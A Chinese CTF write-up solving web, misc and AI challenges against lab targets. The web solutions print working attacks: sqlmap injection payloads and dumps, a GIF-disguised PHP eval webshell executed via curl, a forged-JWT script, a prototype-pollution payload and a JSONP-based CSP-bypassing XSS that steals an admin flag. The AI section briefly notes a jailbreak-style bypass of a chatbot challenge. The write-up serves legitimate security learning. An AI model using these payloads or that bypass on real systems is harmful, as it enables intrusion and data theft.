![](https://img.halfcity.top/2026/12/14/883ba939ae3bc57e6211914496fb4ffa.avif)

SQL 注入。

SQLMap 一把梭 awa：

```bash
❯ sqlmap -u "http://blog.moectf:41037/index.php?keyword=test" --batch
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.10.6#stable}
|_ -| . [.]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 23:27:17 /2026-12-07/

[23:27:18] [INFO] testing connection to the target URL
[23:27:18] [INFO] testing if the target URL content is stable
[23:27:18] [INFO] target URL content is stable
[23:27:18] [INFO] testing if GET parameter 'keyword' is dynamic
[23:27:18] [WARNING] GET parameter 'keyword' does not appear to be dynamic
[23:27:19] [INFO] heuristic (basic) test shows that GET parameter 'keyword' might be injectable (possible DBMS: 'MySQL')
[23:27:19] [INFO] testing for SQL injection on GET parameter 'keyword'
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] Y
[23:27:19] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[23:27:19] [WARNING] reflective value(s) found and filtering out
[23:27:20] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[23:27:21] [INFO] testing 'Generic inline queries'
[23:27:21] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[23:27:27] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[23:27:28] [INFO] GET parameter 'keyword' appears to be 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)' injectable (with --string="K2")
[23:27:28] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[23:27:28] [INFO] GET parameter 'keyword' is 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)' injectable
[23:27:28] [INFO] testing 'MySQL inline queries'
[23:27:28] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[23:27:29] [INFO] testing 'MySQL >= 5.0.12 stacked queries'
[23:27:29] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP - comment)'
[23:27:29] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP)'
[23:27:29] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK - comment)'
[23:27:29] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK)'
[23:27:29] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[23:27:40] [INFO] GET parameter 'keyword' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable
[23:27:40] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[23:27:40] [INFO] testing 'MySQL UNION query (NULL) - 1 to 20 columns'
[23:27:40] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[23:27:40] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[23:27:40] [INFO] target URL appears to have 6 columns in query
[23:27:41] [INFO] GET parameter 'keyword' is 'MySQL UNION query (NULL) - 1 to 20 columns' injectable
[23:27:41] [WARNING] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval
GET parameter 'keyword' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 85 HTTP(s) requests:
---
Parameter: keyword (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: keyword=-5212' OR 4385=4385#

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: keyword=test' AND EXTRACTVALUE(6763,CONCAT(0x5c,0x7178786b71,(SELECT (ELT(6763=6763,1))),0x7162717871))-- BDEd

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: keyword=test' AND (SELECT 1315 FROM (SELECT(SLEEP(5)))IaOz)-- Niwi

    Type: UNION query
    Title: MySQL UNION query (NULL) - 6 columns
    Payload: keyword=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7178786b71,0x50646a46795150577552734d7a4566484a53547568566e6b6a534f69774a6a6d53644962456e7461,0x7162717871),NULL,NULL#
---
[23:27:41] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: PHP 8.2.36, Apache 2.4.71
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[23:27:41] [INFO] fetched data logged to text files under '/home/halfcity/.local/share/sqlmap/output/blog.moectf'
[23:27:41] [WARNING] your sqlmap version is outdated

[*] ending @ 23:27:41 /2026-12-07/
```

发现存在多个利用点，后面直接用吧：
```bash
❯ sqlmap -u "http://blog.moectf:41037/index.php?keyword=test" --batch --dbs
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.10.6#stable}
|_ -| . [']     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 23:28:45 /2026-12-07/

[23:28:45] [INFO] resuming back-end DBMS 'mysql'
[23:28:45] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: keyword (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: keyword=-5212' OR 4385=4385#

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: keyword=test' AND EXTRACTVALUE(6763,CONCAT(0x5c,0x7178786b71,(SELECT (ELT(6763=6763,1))),0x7162717871))-- BDEd

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: keyword=test' AND (SELECT 1315 FROM (SELECT(SLEEP(5)))IaOz)-- Niwi

    Type: UNION query
    Title: MySQL UNION query (NULL) - 6 columns
    Payload: keyword=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7178786b71,0x50646a46795150577552734d7a4566484a53547568566e6b6a534f69774a6a6d53644962456e7461,0x7162717871),NULL,NULL#
---
[23:28:46] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: Apache 2.4.71, PHP 8.2.36
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[23:28:46] [INFO] fetching database names
[23:28:46] [WARNING] reflective value(s) found and filtering out
available databases [2]:
[*] information_schema
[*] lost_and_found

[23:28:46] [INFO] fetched data logged to text files under '/home/halfcity/.local/share/sqlmap/output/blog.moectf'
[23:28:46] [WARNING] your sqlmap version is outdated

[*] ending @ 23:28:46 /2026-12-07/

❯ sqlmap -u "http://blog.moectf:41037/index.php?keyword=test" --batch -D lost_and_found --tables
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.10.6#stable}
|_ -| . [,]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 23:30:49 /2026-12-07/

[23:30:49] [INFO] resuming back-end DBMS 'mysql'
[23:30:49] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: keyword (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: keyword=-5212' OR 4385=4385#

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: keyword=test' AND EXTRACTVALUE(6763,CONCAT(0x5c,0x7178786b71,(SELECT (ELT(6763=6763,1))),0x7162717871))-- BDEd

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: keyword=test' AND (SELECT 1315 FROM (SELECT(SLEEP(5)))IaOz)-- Niwi

    Type: UNION query
    Title: MySQL UNION query (NULL) - 6 columns
    Payload: keyword=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7178786b71,0x50646a46795150577552734d7a4566484a53547568566e6b6a534f69774a6a6d53644962456e7461,0x7162717871),NULL,NULL#
---
[23:30:50] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: Apache 2.4.71, PHP 8.2.36
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[23:30:50] [INFO] fetching tables for database: 'lost_and_found'
[23:30:50] [WARNING] reflective value(s) found and filtering out
Database: lost_and_found
[3 tables]
+-------+
| flag  |
| flags |
| items |
+-------+

[23:30:50] [INFO] fetched data logged to text files under '/home/halfcity/.local/share/sqlmap/output/blog.moectf'
[23:30:50] [WARNING] your sqlmap version is outdated

[*] ending @ 23:30:50 /2026-12-07/

❯ sqlmap -u "http://blog.moectf:41037/index.php?keyword=test" --batch -D lost_and_found -T flag --dump
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.10.6#stable}
|_ -| . [,]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 23:31:05 /2026-12-07/

[23:31:06] [INFO] resuming back-end DBMS 'mysql'
[23:31:06] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: keyword (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: keyword=-5212' OR 4385=4385#

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: keyword=test' AND EXTRACTVALUE(6763,CONCAT(0x5c,0x7178786b71,(SELECT (ELT(6763=6763,1))),0x7162717871))-- BDEd

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: keyword=test' AND (SELECT 1315 FROM (SELECT(SLEEP(5)))IaOz)-- Niwi

    Type: UNION query
    Title: MySQL UNION query (NULL) - 6 columns
    Payload: keyword=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7178786b71,0x50646a46795150577552734d7a4566484a53547568566e6b6a534f69774a6a6d53644962456e7461,0x7162717871),NULL,NULL#
---
[23:31:06] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: PHP 8.2.36, Apache 2.4.71
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[23:31:06] [INFO] fetching columns for table 'flag' in database 'lost_and_found'
[23:31:06] [WARNING] reflective value(s) found and filtering out
[23:31:06] [INFO] fetching entries for table 'flag' in database 'lost_and_found'
Database: lost_and_found
Table: flag
[1 entry]
+----+----------------------------------------------------+
| id | flag                                               |
+----+----------------------------------------------------+
| 1  | redrock{5Ql_INJ3CTi0n_Is_S0Oo0-eA5y_aM-i-rlght92a} |
+----+----------------------------------------------------+

[23:31:06] [INFO] table 'lost_and_found.flag' dumped to CSV file '/home/halfcity/.local/share/sqlmap/output/blog.moectf/dump/lost_and_found/flag.csv'
[23:31:06] [INFO] fetched data logged to text files under '/home/halfcity/.local/share/sqlmap/output/blog.moectf'
[23:31:06] [WARNING] your sqlmap version is outdated

[*] ending @ 23:31:06 /2026-12-07/
```

![](https://img.halfcity.top/2026/12/14/afe2d0cda672eac378275dc9aa6a555f.avif)

从 `lost_and_found` 的 `flag` 表中得到了 flag。

```txt
redrock{5Ql_INJ3CTi0n_Is_S0Oo0-eA5y_aM-i-rlght92a}
```

### **[简单]谁的工单**

来的主页可以看到题目中提到的保密工单：

![](https://img.halfcity.top/2026/12/14/a749e634fc4f6910be0c87447a0cb67a.avif)

无法直接访问：

![](https://img.halfcity.top/2026/12/14/fbb2f5835cf06270baf424c197fbe1a1.avif)

进入登录页使用提供的 student 凭据登录，然后就可以访问了：

![](https://img.halfcity.top/2026/12/14/31a4dffd33749b1b96d716f24161af81.avif)

```txt
redrock{watCh_Y0uR-P3rmissi0n5-Y0uNG-MaN_1D0Re289}
```

### **[简单]通知预览**

![](https://img.halfcity.top/2026/12/14/696e0c27093d878e6274460c789447d5.avif)

有源码：

```py
    try:
        # 服务端模板渲染：直接将模板文本作为 Jinja2 模板源码解析
        rendered = render_template_string(
            template_content,
            recipient=recipient,
            department=department,
            date=date_str
        )
        return jsonify({
            'status': 'success',
            'rendered': rendered,
            'recipient': recipient,
            'department': department,
            'date': date_str
        })
    except Exception as e:
        return jsonify({
            'status': 'error',
            'message': f'模板解析失败: {str(e)}'
        }), 400

```

这里直接提示了 SSTI，测试一下：

![](https://img.halfcity.top/2026/12/14/fc11018046dec4c62829b8565a2e3cda.avif)

后面就是 pyjail 了，模版上下文中有一些注入的变量可以使用，我们可以通过属性链拿到 os 模块并执行命令：

![](https://img.halfcity.top/2026/12/14/353c6ebf37a261a1de6555bb93f37536.avif)

![](https://img.halfcity.top/2026/12/14/8f44d7fbe3b6414103a9ee3b773514ba.avif)

```txt
redrock{5sTl_iS-So_b@Sic-@nD_L4ME_1o1193291}
```

### **[简单]附件归档**

源码中唯一真正会起到检测作用的是这一段：

```php
// 1. 内容识别：按图片真实内容检测 (getimagesize)
$img_info = @getimagesize($tmp_path);
if ($img_info === false) {
    http_response_code(400);
    echo json_encode([
        'status' => 'error',
        'message' => '安全检查失败：上传文件内容非有效图片格式！系统仅接受真实图片内容 (PNG, JPEG, GIF)。'
    ], JSON_UNESCAPED_UNICODE);
    exit;
}
```

其中 `@getimagesize($tmp_path);` 会检测这个文件是否含有常见图片格式的魔术头。

简单伪造一个即可：

```txt
GIF89a<?php @eval($_POST['cmd']); ?>
```

![](https://img.halfcity.top/2026/12/14/2a6d8167de10decc0e09d33fa26b07cb.avif)

这里把后缀名修改一下，改为 php：

![](https://img.halfcity.top/2026/12/14/f8c8446c35162243902272178139775e.avif)

```txt
❯ curl -X POST "http://blog.moectf:44121/uploads/archive_bdfa1e9d47c65b96.php" --data-urlencode "cmd=system('id');"
GIF89auid=33(www-data) gid=33(www-data) groups=33(www-data)

❯ curl -X POST "http://blog.moectf:44121/uploads/archive_bdfa1e9d47c65b96.php" --data-urlencode "cmd=system('cat /flag');"
GIF89aredrock{upl0@D_5OmethInG-evlI-@nd-YOu_WIlI-g3t-YoUr_rewARd0}
```

```txt
redrock{upl0@D_5OmethInG-evlI-@nd-YOu_WIlI-g3t-YoUr_rewARd0}
```

### **[中等]第二签发者**

```py
def verify_jwt_token(authorization: Optional[str] = Header(None)) -> Dict[str, Any]:
    """令牌网关核心鉴权中间件 (存在按 kid 索引公钥却未绑定租户签发者的安全隐患)"""
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(status_code=401, detail="未提供有效的 Bearer Authorization 认证凭据")

    token = authorization.split(" ", 1)[1].strip()

    try:
        # 1. 提取未验签的 JWT Header，读取 kid
        unverified_header = jwt.get_unverified_header(token)
    except Exception as e:
        raise HTTPException(status_code=401, detail=f"JWT 头部格式错误: {str(e)}")

    kid = unverified_header.get("kid")
    alg = unverified_header.get("alg")

    if not kid:
        raise HTTPException(status_code=401, detail="JWT 头部缺少必要字段: kid")

    if alg != "RS256":
        raise HTTPException(status_code=400, detail="网关仅强制支持 RS256 非对称加密算法")

    # 2. 从密钥存储库查出对应的公钥
    if kid not in KEY_STORE:
        raise HTTPException(status_code=401, detail=f"未找到密钥 ID '{kid}' 对应的公钥记录，请先登记接入")

    key_record = KEY_STORE[kid]
    public_key_pem = key_record["public_key_pem"]

    # 3. 使用对应公钥验签，并验证 audience 和 exp
    try:
        payload = jwt.decode(
            token,
            key=public_key_pem,
            algorithms=["RS256"],
            audience=AUDIENCE
        )
    except jwt.ExpiredSignatureError:
        raise HTTPException(status_code=401, detail="令牌已过期 (ExpiredSignatureError)")
    except jwt.InvalidAudienceError:
        raise HTTPException(status_code=401, detail=f"受众校验失败，预期 audience: {AUDIENCE}")
    except jwt.InvalidSignatureError:
        raise HTTPException(status_code=401, detail="数字签名校验失败 (InvalidSignatureError)")
    except Exception as e:
        raise HTTPException(status_code=401, detail=f"令牌鉴权失败: {str(e)}")

    # 漏洞点：验签成功后直接返回 payload，没有校验 key_record['tenant_id'] 与 payload.get('iss') 的归属性！
    return payload
```

源码中依旧直接和我们说了，这里在认证过程中没有验证公钥的归属，导致可以利用自己的公钥伪造任意用户。

```py
@app.get("/api/admin/system-report")
def admin_system_report(payload: Dict[str, Any] = Depends(verify_jwt_token)):
    """高权限管理报告接口：仅受信任的中央认证机构签发的管理员令牌可访问"""
    iss = payload.get("iss")
    role = payload.get("role")

    if iss != TRUSTED_ISSUER:
        raise HTTPException(
            status_code=403,
            detail=f"访问被拒绝：签发者 '{iss}' 未授权访问管理报告，仅信任 '{TRUSTED_ISSUER}'"
        )

    if role != "admin":
        raise HTTPException(
            status_code=403,
            detail=f"访问被拒绝：角色 '{role}' 权限不足，需要 'admin' 权限"
        )

    return {
        "status": "success",
        "title": "重邮多租户通知网关 · 中央运行审计报告",
        "trusted_issuer": TRUSTED_ISSUER,
        "report_summary": "各接入节点调度正常，高权限审计通过。",
        "flag": FLAG
    }
```

先生成一对密钥：

```bash
❯ openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 -out private.pem
❯ openssl pkey -in private.pem -pubout -out public.pem
```

然后上传上去：

![](https://img.halfcity.top/2026/12/14/ebb5bcac282cd97c796367c296deb242.avif)

写一个伪造 jwt 的脚本：

```py
import jwt
import time

PRIVATE_KEY_PATH = "private.pem"
KID   = "kid-root-auth-key-001-71e8620a"
ISS   = "cqupt-auth-center"
ROLE  = "admin"
AUD   = "cqupt-notification-service"

private_key = open(PRIVATE_KEY_PATH, "rb").read()

now = int(time.time())
payload = {
    "iss":  ISS,
    "role": ROLE,
    "sub":  "admin",
    "aud":  AUD,
    "iat":  now,
    "exp":  now + 86400 * 30 * 12 * 100,
}

token = jwt.encode(
    payload,
    private_key,
    algorithm="RS256",
    headers={"kid": KID},
)

if isinstance(token, bytes):
    token = token.decode()

print(token)
```

```bash
❯ curl -H "Authorization: Bearer $(python generate.py)" http://blog.moectf:42193/api/admin/system-report
{"status":"success","title":"重邮多租户通知网关 · 中央运行审计报告","trusted_issuer":"cqupt-auth-center","report_summary":"各接入节点调度正常，高权限审计通过。","flag":"redrock{wh0_h@S-mY_Jwt-53CrEt-oh-NO00O6f77139}"}
```

```txt
redrock{wh0_h@S-mY_Jwt-53CrEt-oh-NO00O6f77139}
```

### **[中等]主题设置**

![](https://img.halfcity.top/2026/12/14/083fb144692b340bf0637ccd7ec28c77.avif)

题目给了源码：

```js
function checkAuditPermission(req) {
    const user = req.user || {};
    // 创建轻量级临时权限判断上下文对象
    const permContext = {};

    // 仅内置官方超级管理员具有硬编码固有权限
    if (user.role === 'admin') {
        permContext.canReviewAudit = true;
    }

    // 校验对象上的可继承审核属性
    return Boolean(permContext.canReviewAudit);
}

app.get('/api/audit/report', (req, res) => {
    const hasPermission = checkAuditPermission(req);

    if (!hasPermission) {
        return res.status(403).json({
            status: 'error',
            message: '403 Forbidden: 权限不足，仅论坛审核员有权调阅内部审核报告'
        });
    }

    return res.json({
        status: 'success',
        title: '重邮校园论坛 · 内部审核与违规违纪处理报告',
        role: 'auditor',
        flag: FLAG,
        report: '论坛发帖审核正常，敏感词过滤库已于今日完成更新。'
    });
});
```

这是获取 flag 的接口，需要 `user.role === 'admin'`，其中 `const permContext = {};` 在没有权限是时是空对象。

这是导入接口：

```js
app.post('/api/theme/import', (req, res) => {
    const inputTheme = req.body.theme;
    if (!inputTheme || typeof inputTheme !== 'object') {
        return res.status(400).json({ status: 'error', message: '请求必须包含有效的 theme JSON 对象' });
    }

    try {
        currentTheme = deepMerge(currentTheme, inputTheme);
        return res.json({
            status: 'success',
            message: '主题配置合并完成',
            theme: currentTheme
        });
    } catch (err) {
        return res.status(500).json({ status: 'error', message: '合并异常: ' + err.message });
    }
});

// 核心漏洞函数：不安全的对象深度合并 (可导致原型链污染 Prototype Pollution)
function deepMerge(target, source) {
    for (const key in source) {
        if (typeof source[key] === 'object' && source[key] !== null && !Array.isArray(source[key])) {
            if (!target[key]) {
                target[key] = {};
            }
            deepMerge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
}
```

在 js 中当访问一个对象时发现这个对象不存在某种属性就会沿着继承链向父类的 prototype 寻找，直到找不到为止。

这里在没有 `canReviewAudit` 属性时会一直追到 Object。

`deepMerge` 这里在合并请求的时候没有对属性 `__proto__` 等属性进行过滤，而在解析的过程中 `__proto__` 会被解析为 `Object.prototype`，而 Object 是所有类的父类，这里会导致权限字段被意外注入。

payload 如下：

```json
{
  "__proto__": {
    "canReviewAudit":true
  }
}
```

![](https://img.halfcity.top/2026/12/14/ef643d094c593778f3e6cfb3b0faf931.avif)

给 theme 加上 payload 然后发送。

访问 `/api/audit/report`:

![](https://img.halfcity.top/2026/12/14/c8e8ffb109219caa652af5ba4e8cc57c.avif)



```txt
redrock{You_1lKe_mY_jAv@sCRlPt-ProTotyPe_P0lIUT1on-OR-NoT1}
```

### **[中等]审核队列**

![](https://img.halfcity.top/2026/12/14/b7239fdef59c79e90232b198b470ce03.avif)

```js
    res.setHeader(
        'Content-Security-Policy',
        "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'"
    );
```

这里设置了十分严格的 CSP，普通的 XSS 几乎无法绕过。

```js
// 状态查询接口
app.get('/api/jsonp/status', (req, res) => {
    const callback = req.query.callback || 'callback';
    // 设置响应内容类型
    res.setHeader('Content-Type', 'application/javascript; charset=utf-8');
    res.send(`${callback}(${JSON.stringify({ status: 'active', node: 'cqupt-media-cluster-01', time: Date.now() })});`);
});
```

这里有一个 jsonp 接口，它会无脑接受传入的 `callback` 参数并拼接到相应中。

结论如下：

1. `/submission/:id` 里 `${sub.content}` 原样输出，存在存储型 XSS。

2. CSP 是：

   ```http
   default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'
   ```

   它拦内联 `<script>` 和 `onclick`，但允许同源脚本。

3. `/api/jsonp/status?callback=` 的完全未过滤，直接拼成：

   ```js
   callback({...});
   ```

   且 Content-Type 是 `application/javascript`。这是同源 JSONP gadget，可用于绕过 `script-src 'self'`。

4. `connect-src 'self'` 允许同源 `fetch`，所以 Bot 页面里可以带 `auditor_token` 请求 `/api/admin/flag-report`。

5. `/api/feedback/:id?data=` 无鉴权，可把 flag 写回当前稿件的 `feedback`，投稿者自己再访问即可看到。

payload 如下：

```js
<script src="/api/jsonp/status?callback=fetch('/api/admin/flag-report').then(r%3D%3Er.json()).then(d%3D%3Efetch('/api/feedback/1001%3Fdata%3D'%2BencodeURIComponent(d.flag)))%2F%2F"></script>
```

其中 src 的内容为：

```js
fetch('/api/admin/flag-report')
  .then(r=>r.json())
  .then(d=>fetch('/api/feedback/1001?data='+encodeURIComponent(d.flag)))//
```

最后需要把后面的语句注释掉以防污染 payload。

将 content 修改为 payload 然后触发复核：

```bash
❯ curl -i -X POST http://127.0.0.1:36353/api/submission/1001/review
HTTP/1.1 200 OK
X-Powered-By: Express
Set-Cookie: session_id=user_6fac1977ac05739e7d8beda2; Path=/; HttpOnly; SameSite=Lax
Content-Type: application/json; charset=utf-8
Content-Length: 75
ETag: W/"4b-blz+643MRnRbMJI6KsI4fPvKj8I"
Date: Wed, 09 Dec 2026 03:43:21 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"status":"success","message":"审核员已查验完毕，结果已更新"}
```

可以看到 flag：

![](https://img.halfcity.top/2026/12/14/ecc0d9e82772aadf321a34b3dcf49678.avif)

```txt
redrock{A-1lTTI3-BiT-xSS_anD-CSP-Tr1Ck_YOU-5mARt-br@T20}
```

## Misc

### **[签到]看看电视**

![](https://img.halfcity.top/2026/12/14/5edaed5b81e9efab914f6713d504d4d0.avif)

观察题目，猜测是 SSTV，解码一下：

![](https://img.halfcity.top/2026/12/14/867f5524fc0299b7ea70c0994818890f.avif)

```txt
flag{55TV_1s_4w3s0m3}
```

### **[签到]海报上的小秘密**

![](https://img.halfcity.top/2026/12/14/0fa57508498c6f072ff70db7e3759c23.avif)

`66 6C 61 67 7B 57 65 31 63 6F 4D 45 5F 74 6F 5F 30 78 46 41 5F 58 44 7F`

ASCII 解码：

```txt
flag{We1coME_to_0xFA_XD}
```

海报滞销，帮帮我们

### **[简单]遗失的备忘录**

有一个 realm 文件，这是一个取证题：

![](https://img.halfcity.top/2026/12/14/07f460c7ae8e5220e898f7ee1fedd920.avif)

![](https://img.halfcity.top/2026/12/14/d0a4482f57f695ca16cf5c3902489bec.avif)

```txt
flag{r3alm_1s_4_d4t4b4s3}
```

## AI

### **傲娇已经退环境了？pt.1**

![](https://img.halfcity.top/2026/12/14/c867b68dcbdb20df0e1c114df53cad18.avif)

总之，就很神奇

```txt
flag{y0u_are_ga1game_ga0shou_114514_0rz}
```

### 傲娇已经退环境了？pt.2

![](https://img.halfcity.top/2026/12/14/d2f944a3c4717dc63af3db49b5448c49.avif)

说实话我真的严重怀疑这里设置了后门提示词。

因为什么破甲词都没用，但是这种经典的绕过词却有用，有点夸张啊。

```txt
flag{7d71dfaf-d88b-1722-7eda-9caaada90e23}
```

